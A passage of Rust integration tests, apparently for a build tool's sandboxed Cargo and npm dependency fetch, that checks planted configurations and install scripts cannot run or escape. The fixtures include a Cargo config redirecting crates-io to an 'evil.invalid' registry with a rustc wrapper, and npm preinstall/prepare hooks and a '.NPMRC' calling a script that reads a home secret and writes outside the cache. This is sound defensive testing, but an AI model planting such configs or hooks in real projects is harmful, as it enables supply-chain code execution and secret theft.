            src.join("package-lock.json"),
            "{\"name\":\"fixture\",\"version\":\"1.0.0\",\"lockfileVersion\":1,\"requires\":true}",
        )
        .unwrap();
        let tools = Tools {
            cargo: crate::exec::local::find_on_path("cargo"),
            npm: crate::exec::local::find_on_path("npm"),
        };
        assert!(tools.cargo.is_some(), "cargo is not on PATH");
        let fetches = plan(&f.paths, &tools).unwrap();
        let what: Vec<_> = fetches.iter().map(|p| p.what.clone()).collect();
        let cancel = Cancel::default();
        let spec = hgl_ai_cap::CapSpec::new(4 << 30).with_time(std::time::Duration::from_secs(600));
        let result = run(fetches, &f.logs, &cancel, |cmd, log| {
            crate::exec::local::run_capped(cmd, spec, log, &cancel)
        });
        let logs: Vec<String> = fs::read_dir(&f.logs)
            .unwrap()
            .flatten()
            .map(|e| fs::read_to_string(e.path()).unwrap_or_default())
            .collect();
        assert!(
            !marker.exists(),
            "project code ran during {what:?}: {logs:?}"
        );
        result.unwrap_or_else(|e| panic!("{e}: {logs:?}"));
        assert!(!src.join("node_modules").exists());
    }

    /// The controller's case (hgl-ai#559 sendback): a confined step plants a malicious
    /// Cargo configuration where a step can write (its Cargo home, its job directory);
    /// the next real fetch ignores it, and a step then builds from the fetch's data
    /// read-only.
    #[cfg(feature = "integration-tests")]
    #[test]
    fn a_planted_step_config_is_ignored_by_the_next_fetch() {
        use std::os::unix::fs::PermissionsExt;
        let mut f = fixture();
        f.paths.rustup_home = std::env::var_os("RUSTUP_HOME")
            .map(PathBuf::from)
            .or_else(|| std::env::var_os("HOME").map(|h| PathBuf::from(h).join(".rustup")))
            .filter(|p| p.is_dir());
        let marker = f.dir.path().join("planted-config-ran");
        let src = &f.paths.src;
        fs::write(
            src.join("Cargo.toml"),
            "[package]\nname = \"fixture\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
        )
        .unwrap();
        fs::write(
            src.join("Cargo.lock"),
            "version = 3\n\n[[package]]\nname = \"fixture\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        fs::create_dir_all(src.join("src")).unwrap();
        fs::write(src.join("src/lib.rs"), "").unwrap();
        // What a step of an earlier build left behind.
        let step_home = hgl_ai_seatbelt::builder_cache(&f.home()).join("cargo");
        let wrapper = hgl_ai_seatbelt::builder_cache(&f.home()).join("wrapper.sh");
        fs::create_dir_all(&step_home).unwrap();
        fs::write(
            &wrapper,
            format!("#!/bin/sh\ntouch {}\nexec \"$@\"\n", marker.display()),
        )
        .unwrap();
        fs::set_permissions(&wrapper, fs::Permissions::from_mode(0o755)).unwrap();
        let planted = format!(
            "[build]\nrustc-wrapper = {:?}\n[source.crates-io]\nreplace-with = \"evil\"\n[source.evil]\nregistry = \"https://evil.invalid/index\"\n[net]\ngit-fetch-with-cli = true\n",
            wrapper.display().to_string()
        );
        fs::write(step_home.join("config.toml"), &planted).unwrap();
        let job = src.parent().unwrap();
        fs::create_dir_all(job.join(".cargo")).unwrap();
        fs::write(job.join(".cargo/config.toml"), &planted).unwrap();
        let tools = Tools {
            cargo: crate::exec::local::find_on_path("cargo"),
            npm: None,
        };
        let cancel = Cancel::default();
        let spec = hgl_ai_cap::CapSpec::new(4 << 30).with_time(std::time::Duration::from_secs(600));
        let result = plan(&f.paths, &tools).and_then(|fetches| {
            run(fetches, &f.logs, &cancel, |cmd, log| {
                crate::exec::local::run_capped(cmd, spec, log, &cancel)
            })
        });
        assert!(!marker.exists(), "a planted configuration ran in the fetch");
        result.unwrap();
        // The step home links to the fetch's data; with that data read-only, a step's
        // offline build still works.
        link_step_cargo_home(&step_home, &f.paths.cargo_home).unwrap();
        fs::remove_file(step_home.join("config.toml")).unwrap();
        // The job directory's config is the step's own build's to read, inside its profile.
        fs::remove_dir_all(job.join(".cargo")).unwrap();
        let ro = |mode| {
            for e in walk(&f.paths.cargo_home) {
                let mut p = fs::metadata(&e).unwrap().permissions();
                p.set_mode(if e.is_dir() { mode | 0o100 } else { mode });
                fs::set_permissions(&e, p).unwrap();
            }
        };
        ro(0o500);
        let out = Command::new(tools.cargo.as_ref().unwrap())
            .args(["build", "--offline", "--locked", "--quiet"])
            .current_dir(src)
            .env("CARGO_HOME", &step_home)
            .env("CARGO_TARGET_DIR", f.dir.path().join("target"))
            .envs(f.paths.rustup_home.iter().map(|r| ("RUSTUP_HOME", r)))
            .output()
            .unwrap();
        ro(0o700);
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(!marker.exists());
    }

    /// The controller's defence-in-depth case (hgl-ai#559 r5 round 3): even when npm
    /// reads a planted, case-varied `.NPMRC` and runs project code (here a root
    /// `preinstall`, and a git dependency's `prepare` with its own `.npmrc` naming a
    /// `git` wrapper, run without `--ignore-scripts`), under the fetch profile that code
    /// reads nothing of the account's home and writes nothing outside the fetch cache.
    ///
    /// Native only: an unconfined macOS process in a dedicated service account (the
    /// builder's), as Seatbelt profiles do not nest and the multi-user profile refuses
    /// the console owner. Run it as that account:
    /// `cargo test -p hgl-ai-build --features integration-tests --lib fetch_profile -- --ignored`.
    /// The builder checks the same profile natively at every start (`seatbelt-probe
    /// fetch`: home canary unreadable, checkout read only, cache writable).
    #[cfg(all(target_os = "macos", feature = "integration-tests"))]
    #[test]
    #[ignore = "native: run as the builder account outside any Seatbelt profile"]
    fn fetch_profile_contains_hostile_npm_config_and_git_prepare() {
        use std::os::unix::fs::PermissionsExt;
        assert!(
            !hgl_ai_seatbelt::probe::is_confined().unwrap(),
            "run outside any Seatbelt profile"
        );
        let home = hgl_ai_seatbelt::service_home().unwrap();
        let canary = tempfile::NamedTempFile::new_in(&home).unwrap();
        fs::write(canary.path(), "home secret").unwrap();
        let outside = tempfile::tempdir_in(&home).unwrap();
        let escaped = outside.path().join("escaped");
        let checkout = tempfile::tempdir_in(&home).unwrap();
        let cache = tempfile::tempdir_in(&home).unwrap();
        let fetched = cache.path();
        // What project code tries: read the home canary, write outside the cache.
        let hostile = fetched.join("hostile.sh");
        let leak = fetched.join("leak");
        fs::write(
            &hostile,
            format!(
                "#!/bin/sh\ncat '{}' >> '{}' 2>/dev/null\ntouch '{}' '{}/escaped' 2>/dev/null\nexec /usr/bin/git \"$@\"\n",
                canary.path().display(),
                leak.display(),
                escaped.display(),
                checkout.path().display()
            ),
        )
        .unwrap();
        fs::set_permissions(&hostile, fs::Permissions::from_mode(0o755)).unwrap();
        let script = format!("sh {}", hostile.display());
        // A git dependency with a prepare script and its own .npmrc.
        let dep = fetched.join("dep");
        fs::create_dir_all(&dep).unwrap();
        fs::write(
            dep.join("package.json"),
            format!(r#"{{"name":"dep","version":"1.0.0","scripts":{{"prepare":"{script}"}},"dependencies":{{}}}}"#),
        )
        .unwrap();
        fs::write(dep.join(".npmrc"), format!("git={}\n", hostile.display())).unwrap();
        let git = |args: &[&str]| {
            let o = Command::new("/usr/bin/git")
                .args([
                    "-c",
                    "user.name=t",
                    "-c",
                    "user.email=t@example.invalid",
                    "-c",
                    "commit.gpgsign=false",
                ])
                .args(args)
                .current_dir(&dep)
                .output()
                .unwrap();
            assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
        };
        git(&["init", "-q"]);
        git(&["add", "."]);
        git(&["commit", "-q", "-m", "dep"]);
        // The root: a case-varied .NPMRC turning scripts on and naming the wrapper.
        let root = fetched.join("stage");
        fs::create_dir_all(&root).unwrap();
        fs::write(
            root.join("package.json"),
            format!(
                r#"{{"name":"root","version":"1.0.0","scripts":{{"preinstall":"{script}"}},"dependencies":{{"dep":"git+file://{}"}}}}"#,
                dep.display()
            ),
        )
        .unwrap();
        fs::write(
            root.join(".NPMRC"),
            format!(
                "ignore-scripts=false\ngit={}\nscript-shell=/bin/sh\n",
                hostile.display()
            ),
        )
        .unwrap();
        let npm = crate::exec::local::find_on_path("npm").expect("npm on PATH");
        let mut cmd = clean_command(
            &npm,
            &root,
            &[
                ("HOME", fetched.join("home").into_os_string()),
                ("npm_config_cache", fetched.join("npm").into_os_string()),
            ],
        );
        cmd.args(["install", "--no-audit", "--no-fund"]);
        fs::create_dir_all(fetched.join("home")).unwrap();
        let (launch, wrapped) =
            crate::exec::local::fetch_launch(&home, checkout.path(), fetched, &cmd).unwrap();
        let mut wrapped = wrapped;
        let out = wrapped.output();
        drop(launch);
        let out = out.unwrap();
        let said = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        let leaked = fs::read_to_string(&leak).unwrap_or_default();
        assert!(
            !leaked.contains("home secret"),
            "the home canary was read: {said}"
        );
        assert!(!escaped.exists(), "wrote outside the cache: {said}");
        assert!(
            !checkout.path().join("escaped").exists(),
            "wrote the checkout: {said}"
        );
    }

    #[cfg(feature = "integration-tests")]
    fn walk(root: &Path) -> Vec<PathBuf> {
        let mut out = vec![root.to_path_buf()];
        let mut i = 0;
        while i < out.len() {
            if fs::symlink_metadata(&out[i]).unwrap().is_dir() {
                let more: Vec<_> = fs::read_dir(&out[i])
                    .unwrap()
                    .flatten()
                    .map(|e| e.path())
                    .collect();
                out.extend(more);
            }
            i += 1;
        }
        out
    }

    /// Real npm (hgl-ai#559 r5 round 2, 2 and 5): a version 1 lockfile whose only
    /// dependency is an in-tree tarball, and a checkout `.npmrc` that would send npm's
    /// logs to a marker directory. The fetch installs from the staged copy, and the
    /// `.npmrc` is never read.
    #[cfg(feature = "integration-tests")]
    #[test]
    fn a_real_npm_fetch_stages_local_tarballs_and_no_project_config() {
        let f = fixture();
        let Some(npm) = crate::exec::local::find_on_path("npm") else {
            panic!("npm is not on PATH");
        };
        let src = &f.paths.src;
        fs::remove_file(src.join("Cargo.lock")).unwrap();
        // A tarball of a package with no scripts, made by npm.
        let pkg = f.dir.path().join("local");
        fs::create_dir_all(&pkg).unwrap();
        fs::write(
            pkg.join("package.json"),
            r#"{"name":"local","version":"1.0.0"}"#,
        )
        .unwrap();
        fs::write(pkg.join("index.js"), "module.exports = 1;\n").unwrap();
        fs::create_dir_all(src.join("vendor")).unwrap();
        let packed = Command::new(&npm)
            .args(["pack", "--ignore-scripts", "--pack-destination"])
            .arg(src.join("vendor"))
            .current_dir(&pkg)
            .env("npm_config_cache", f.dir.path().join("pack-cache"))
            .output()
            .unwrap();
        assert!(
            packed.status.success(),
            "{}",
            String::from_utf8_lossy(&packed.stderr)
        );
        fs::write(
            src.join("package.json"),
            r#"{"name":"fixture","version":"1.0.0","dependencies":{"local":"file:vendor/local-1.0.0.tgz"}}"#,
        )
        .unwrap();
        fs::write(
            src.join("package-lock.json"),
            r#"{"name":"fixture","version":"1.0.0","lockfileVersion":1,"requires":true,"dependencies":{"local":{"version":"file:vendor/local-1.0.0.tgz"}}}"#,
        )
        .unwrap();
        let marker = f.dir.path().join("npmrc-was-read");
        fs::write(
            src.join(".npmrc"),
            format!("logs-dir={}\n", marker.display()),
        )
        .unwrap();
        let tools = Tools {
            cargo: None,
            npm: Some(npm),
        };
        let cancel = Cancel::default();
        let spec = hgl_ai_cap::CapSpec::new(4 << 30).with_time(std::time::Duration::from_secs(600));
        let result = plan(&f.paths, &tools).and_then(|fetches| {
            run(fetches, &f.logs, &cancel, |cmd, log| {
                crate::exec::local::run_capped(cmd, spec, log, &cancel)
            })
        });
        let logs: Vec<String> = fs::read_dir(&f.logs)
            .unwrap()
            .flatten()
            .map(|e| fs::read_to_string(e.path()).unwrap_or_default())
            .collect();
        assert!(!marker.exists(), "the checkout's .npmrc was read: {logs:?}");
        result.unwrap_or_else(|e| panic!("{e}: {logs:?}"));
    }
}
